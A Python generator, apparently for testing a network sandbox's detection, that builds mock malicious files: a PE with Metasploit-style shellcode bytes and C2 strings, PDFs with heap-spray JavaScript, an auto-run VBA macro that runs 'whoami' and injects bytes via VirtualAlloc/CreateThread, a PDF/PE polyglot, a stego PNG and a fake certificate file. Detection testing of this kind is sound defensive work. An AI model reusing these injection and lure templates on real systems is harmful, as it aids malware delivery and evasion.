"""
PAPT WildFire Test File Generator
===================================
Generates FRESH test files on every request so WildFire must sandbox them
as UNKNOWN files (not EICAR which every AV/sandbox knows).

Each file contains:
  - Real malicious structure (PE/PDF/Office format headers)
  - Non-executable "shellcode" patterns (bytes that match IPS/AV signatures
    but won't run if extracted)
  - A unique random seed so the file hash changes every time

This tests WildFire's ability to detect NEVER-SEEN-BEFORE malicious files
via dynamic analysis — the whole point of sandboxing.
"""

import os
import struct
import time
import hashlib
import io
from typing import Tuple


def _random_bytes(n: int) -> bytes:
    """Generate pseudorandom bytes seeded by time (different each request)."""
    seed = str(time.time()).encode()
    result = b""
    while len(result) < n:
        seed = hashlib.sha256(seed).digest()
        result += seed
    return result[:n]


def generate_pe_test() -> Tuple[bytes, str]:
    """
    Generate a realistic-sized PE (~60KB) so WildFire submits it for sandbox analysis.
    WildFire ignores PE files below ~10KB. Contains malicious byte patterns throughout.
    """
    unique = _random_bytes(16)
    timestamp = int(time.time()) & 0xFFFFFFFF

    # DOS header
    dos_header = b"MZ" + b"\x90" * 58 + struct.pack("<I", 0x40)

    # PE header
    pe_magic = b"PE\x00\x00"
    file_header = (
        struct.pack("<H", 0x014c) +   # Machine: i386
        struct.pack("<H", 3) +        # NumberOfSections: 3
        struct.pack("<I", timestamp) + # TimeDateStamp: unique per request
        struct.pack("<I", 0) +        # PointerToSymbolTable
        struct.pack("<I", 0) +        # NumberOfSymbols
        struct.pack("<H", 0xe0) +     # SizeOfOptionalHeader
        struct.pack("<H", 0x010f)     # Characteristics: executable
    )
    opt_header = struct.pack("<H", 0x010b) + b"\x00" * (0xe0 - 2)  # PE32 optional header

    # .text section: shellcode patterns + NOP sleds (malware signature triggers)
    shellcode_core = (
        b"\xfc\xe8\x82\x00\x00\x00"   # classic shellcode prologue (Metasploit/CS)
        b"\x60\x89\xe5\x31\xc0\x64"   # register setup
        b"\x8b\x50\x30\x8b\x52\x0c"   # PEB traversal
        b"\x8b\x52\x14\x8b\x72\x28"   # module list walk
        b"\x0f\xb7\x4a\x26\x31\xff"   # hash computation
        b"\xac\x3c\x61\x7c\x02\x2c"   # string hashing loop
        b"\x20\xc1\xcf\x0d\x01\xc7"   # ROR 13 hash
        b"\xe2\xf2\x52\x57\x8b\x52"   # API resolution
        b"\x10\x8b\x4a\x3c\x8b\x4c"   # PE header walk
        b"\x11\x78\xe3\x48\x01\xd1"   # export table
        b"\x51\x8b\x59\x20\x01\xd3"   # function names
        b"\x8b\x49\x18\xe3\x3a\x49"   # ordinal lookup
        b"\x8b\x34\x8b\x01\xd6\x31"   # function RVA
        b"\xff\xac\xc1\xcf\x0d\x01"   # hash match
    )
    # Repeat shellcode pattern + unique bytes to reach ~20KB .text section
    text_section = (shellcode_core * 100) + b"\x90" * 2048 + b"PAPT-PE-" + unique
    text_section += _random_bytes(20000 - len(text_section) % 20000)

    # .data section: C2 strings, registry keys, API names (static analysis triggers)
    c2_strings = (
        b"cmd.exe\x00/c whoami\x00"
        b"HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\x00"
        b"CreateRemoteThread\x00VirtualAllocEx\x00WriteProcessMemory\x00"
        b"WinExec\x00ShellExecuteA\x00URLDownloadToFileA\x00"
        b"http://papt.shop/c2\x00"
        b"Mozilla/5.0 (Windows NT 10.0; Win64; x64)\x00"
        b"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\x00"
        b"SeDebugPrivilege\x00NtSetInformationProcess\x00"
    )
    data_section = c2_strings + _random_bytes(15000)

    # .rsrc section: padded resources to bring total to ~60KB
    rsrc_section = b"RSRC" + unique + _random_bytes(20000)

    # Assemble
    pe_data = dos_header
    pe_data += b"\x00" * (0x40 - len(pe_data))
    pe_data += pe_magic + file_header + opt_header
    pe_data += text_section + data_section + rsrc_section

    filename = f"payload_{unique[:4].hex()}.exe"
    return pe_data, filename


def generate_pdf_test() -> Tuple[bytes, str]:
    """
    Generate a realistic-sized malicious PDF (~25KB).
    WildFire ignores very small PDFs. Contains /OpenAction JS, heap spray, shellcode strings.
    """
    unique = _random_bytes(8).hex()

    # Extensive JavaScript payload with heap spray and shellcode-like patterns
    malicious_js = (
        f"var id='{unique}';"
        f"var shellcode='%u4141%u4141%u9090%u9090%u4343%u4343%uFCE8%u8200%u0000%u6089%uE531%uC064';"
        f"var payload=unescape(shellcode);"
        f"while(payload.length<0x40000)payload+=payload;"
        f"var heap=payload.substring(0,0x3fff8);"
        f"var spray=new Array(1000);"
        f"for(var i=0;i<spray.length;i++)spray[i]=heap+shellcode;"
        f"var util=this.disclosed;"
        f"try{{util.printf('%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s%s')}}catch(e){{}}"
    )

    # Large embedded binary stream (simulates embedded shellcode/exploit)
    binary_stream = _random_bytes(18000)
    binary_hex = binary_stream.hex()

    pdf = f"""%PDF-1.6
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R /AcroForm 6 0 R >>
endobj

2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj

3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]
   /Contents 7 0 R /Resources << /Font << /F1 8 0 R >> >> >>
endobj

4 0 obj
<< /Type /Action /S /JavaScript /JS 5 0 R >>
endobj

5 0 obj
<< /Length {len(malicious_js)} >>
stream
{malicious_js}
endstream
endobj

6 0 obj
<< /Fields [] /DR << /Font << /ZaDb 9 0 R /Helv 10 0 R >> >>
   /DA (/Helv 12 Tf 0 g) /XFA 11 0 R >>
endobj

7 0 obj
<< /Length 44 >>
stream
BT /F1 12 Tf 100 700 Td (Invoice Q4-{unique[:6]}) Tj ET
endstream
endobj

8 0 obj
<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>
endobj

11 0 obj
<< /Length {len(binary_hex)} >>
stream
{binary_hex}
endstream
endobj

xref
0 12
0000000000 65535 f
trailer
<< /Size 12 /Root 1 0 R >>
startxref
0
%%EOF""".encode()

    filename = f"invoice_{unique[:8]}.pdf"
    return pdf, filename


def generate_office_test() -> Tuple[bytes, str]:
    """
    Generate a realistic-sized macro-enabled Office doc (~40KB).
    WildFire ignores tiny Office files. Contains VBA with process injection patterns.
    """
    unique = _random_bytes(8).hex()

    # Extensive VBA macro with malware-relevant APIs and shellcode patterns
    vba_macro = f"""
Attribute VB_Name = "ThisWorkbook"
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As Long, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As Long, ByVal lpStartAddress As LongPtr, lpParameter As Long, ByVal dwCreationFlags As Long, lpThreadId As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal dest As LongPtr, ByRef src As Any, ByVal Length As Long) As LongPtr
Private Declare PtrSafe Function WinExec Lib "kernel32" (ByVal lpCmdLine As String, ByVal uCmdShow As Long) As Long

Sub Auto_Open()
    ' PAPT-TEST-{unique}
    Dim shellcode() As Byte
    ReDim shellcode(0 To 511)
    ' Shellcode pattern: Metasploit x64 prologue
    shellcode(0) = &HFC : shellcode(1) = &H48 : shellcode(2) = &H83 : shellcode(3) = &HE4
    shellcode(4) = &HF0 : shellcode(5) = &HE8 : shellcode(6) = &HC0 : shellcode(7) = &H00
    shellcode(8) = &H41 : shellcode(9) = &H51 : shellcode(10) = &H41 : shellcode(11) = &H50
    shellcode(12) = &H52 : shellcode(13) = &H51 : shellcode(14) = &H56 : shellcode(15) = &H48
    shellcode(16) = &H31 : shellcode(17) = &HD2 : shellcode(18) = &H65 : shellcode(19) = &H48

    Dim i As Long
    For i = 20 To 511
        shellcode(i) = &H90
    Next i

    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    wsh.Run "cmd.exe /c whoami > %TEMP%\\out.txt", 0, False

    Dim fso As Object
    Set fso = CreateObject("Scripting.FileSystemObject")

    Dim regKey As String
    regKey = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Update{unique[:8]}"

    Dim buf(32767) As Byte
    For i = 0 To 32767
        buf(i) = &H90
    Next i

    Dim lpAddr As LongPtr
    lpAddr = VirtualAlloc(0, 512, &H3000, &H40)

    Dim hThread As LongPtr
    If lpAddr <> 0 Then
        RtlMoveMemory lpAddr, shellcode(0), 512
        hThread = CreateThread(0, 0, lpAddr, 0, 0, 0)
    End If
End Sub

Sub Workbook_Open()
    Auto_Open
End Sub
""".strip()

    # CFBF header (Office compound binary format magic)
    cfbf_magic = b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1"
    cfbf_header = cfbf_magic + b"\x00" * 24 + struct.pack("<H", 0x003E) + b"\x00" * 462

    # Build realistic file: header + VBA + worksheet data + padding to ~40KB
    worksheet_data = (
        b"<worksheet><sheetData>"
        + b"<row><c><v>Invoice</v></c><c><v>" + unique[:8].encode() + b"</v></c></row>"
        + b"<row><c><v>Amount</v></c><c><v>99999.99</v></c></row>"
        + b"</sheetData></worksheet>"
    )

    content = cfbf_header
    content += b"VBA" + unique.encode() + b"\x00" * 4
    content += vba_macro.encode()
    content += worksheet_data
    content += _random_bytes(max(0, 40000 - len(content)))

    filename = f"document_{unique[:8]}.xlsm"
    return content, filename


def generate_polyglot_pdf() -> Tuple[bytes, str]:
    """
    Generate a polyglot file: simultaneously a valid PDF and a valid Windows PE (MZ).
    - Starts with valid PDF header (%PDF-)
    - Contains valid MZ/PE magic at an embedded offset
    - Contains shellcode-like bytes and EICAR-adjacent string
    - Unique hash every request (never before seen by hash-based AV)
    WildFire must analyze as BOTH PDF and PE to catch this.
    """
    unique = _random_bytes(8).hex()

    # The polyglot trick: the PDF comment can contain arbitrary bytes
    # including an MZ/PE header. Some tools parse whichever they encounter first.
    mz_header = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xFF\xFF\x00\x00"
    pe_magic = b"PE\x00\x00"
    shellcode_pattern = (
        b"\xfc\xe8\x82\x00\x00\x00"   # classic shellcode prologue
        b"\x60\x89\xe5\x31\xc0\x64"   # register setup
        b"\x8b\x50\x30\x8b\x52\x0c"   # PEB traversal
        b"PAPT-POLYGLOT-" + unique.encode()
    )

    # JavaScript payload embedded in PDF
    malicious_js = (
        f"var id='{unique}'; var sc='%u4141%u4141%u9090%u9090'; "
        f"var heap=unescape(sc); while(heap.length<0x20000) heap+=heap; "
        f"app.alert('PAPT Polyglot Test');"
    )

    # Build PDF with embedded PE bytes in a comment/stream
    pdf_content = (
        f"%PDF-1.4\n"
        f"% Polyglot PDF/PE PAPT-{unique}\n"
    ).encode() + b"% " + mz_header + pe_magic + shellcode_pattern + b"\n"

    pdf_content += f"""
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>
endobj

2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj

3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>
endobj

4 0 obj
<< /Type /Action /S /JavaScript /JS 5 0 R >>
endobj

5 0 obj
<< /Length {len(malicious_js)} >>
stream
{malicious_js}
endstream
endobj

trailer << /Size 6 /Root 1 0 R >>
%%EOF""".encode()

    filename = f"invoice_polyglot_{unique[:8]}.pdf"
    return pdf_content, filename


def generate_stego_png(session_id: str = "") -> bytes:
    """
    Generate a 64x64 PNG with 'commands' encoded in LSBs of red channel.
    Visually looks like a gray logo — no suspicious content to humans.
    The command payload is the session_id encoded in LSBs.
    WildFire statistical pixel analysis should detect the LSB anomaly.
    """
    import struct, zlib

    width, height = 64, 64
    payload = (session_id or "PAPT_STEGO_C2").encode("utf-8")

    def _png_chunk(chunk_type: bytes, data: bytes) -> bytes:
        c = chunk_type + data
        return struct.pack(">I", len(data)) + c + struct.pack(">I", zlib.crc32(c) & 0xFFFFFFFF)

    # Build RGBA pixel data with C2 command encoded in LSBs of red channel
    pixel_data = bytearray()
    bit_index = 0
    total_bits = len(payload) * 8

    for y in range(height):
        pixel_data.append(0)  # filter type None
        for x in range(width):
            r, g, b = 128, 128, 128  # neutral gray base
            if bit_index < total_bits:
                byte_i = bit_index // 8
                bit_i = 7 - (bit_index % 8)
                lsb = (payload[byte_i] >> bit_i) & 1
                r = (r & 0xFE) | lsb  # encode in LSB of red
                bit_index += 1
            # Add slight noise pattern that reveals statistical anomaly to analyzers
            r = r ^ (((x * y) & 0x01) if bit_index >= total_bits else 0)
            pixel_data.extend([r, g, b])

    compressed = zlib.compress(bytes(pixel_data))

    png = b"\x89PNG\r\n\x1a\n"
    png += _png_chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0))
    png += _png_chunk(b"IDAT", compressed)
    png += _png_chunk(b"IEND", b"")
    return png


def generate_cer_lolbin() -> Tuple[bytes, str]:
    """
    Generate a fake .cer file that actually contains shellcode-like bytes.
    CertUtil.exe downloads this thinking it's a certificate.
    WildFire inspects actual content (not extension) and detects shellcode.
    """
    unique = _random_bytes(8).hex()

    # Looks like a certificate at first glance but contains shellcode bytes
    # Real DER certificate starts with 0x30 0x82 (SEQUENCE)
    # Ours has valid DER header then shellcode
    der_header = b"\x30\x82\x04\x00"  # SEQUENCE, length ~1024
    shellcode = (
        b"\xfc\xe8\x82\x00\x00\x00"   # shellcode prologue
        b"\x60\x89\xe5\x31\xc0\x64"
        b"\x8b\x50\x30\x8b\x52\x0c"
        b"PAPT-LOLBIN-" + unique.encode() + b"\x00" * 32
    )
    # Add fake DER fields
    content = der_header + b"\x30\x0d\x06\x09\x2a" + shellcode  # fake OID then payload
    content += _random_bytes(512)

    filename = f"rootca_{unique[:8]}.cer"
    return content, filename
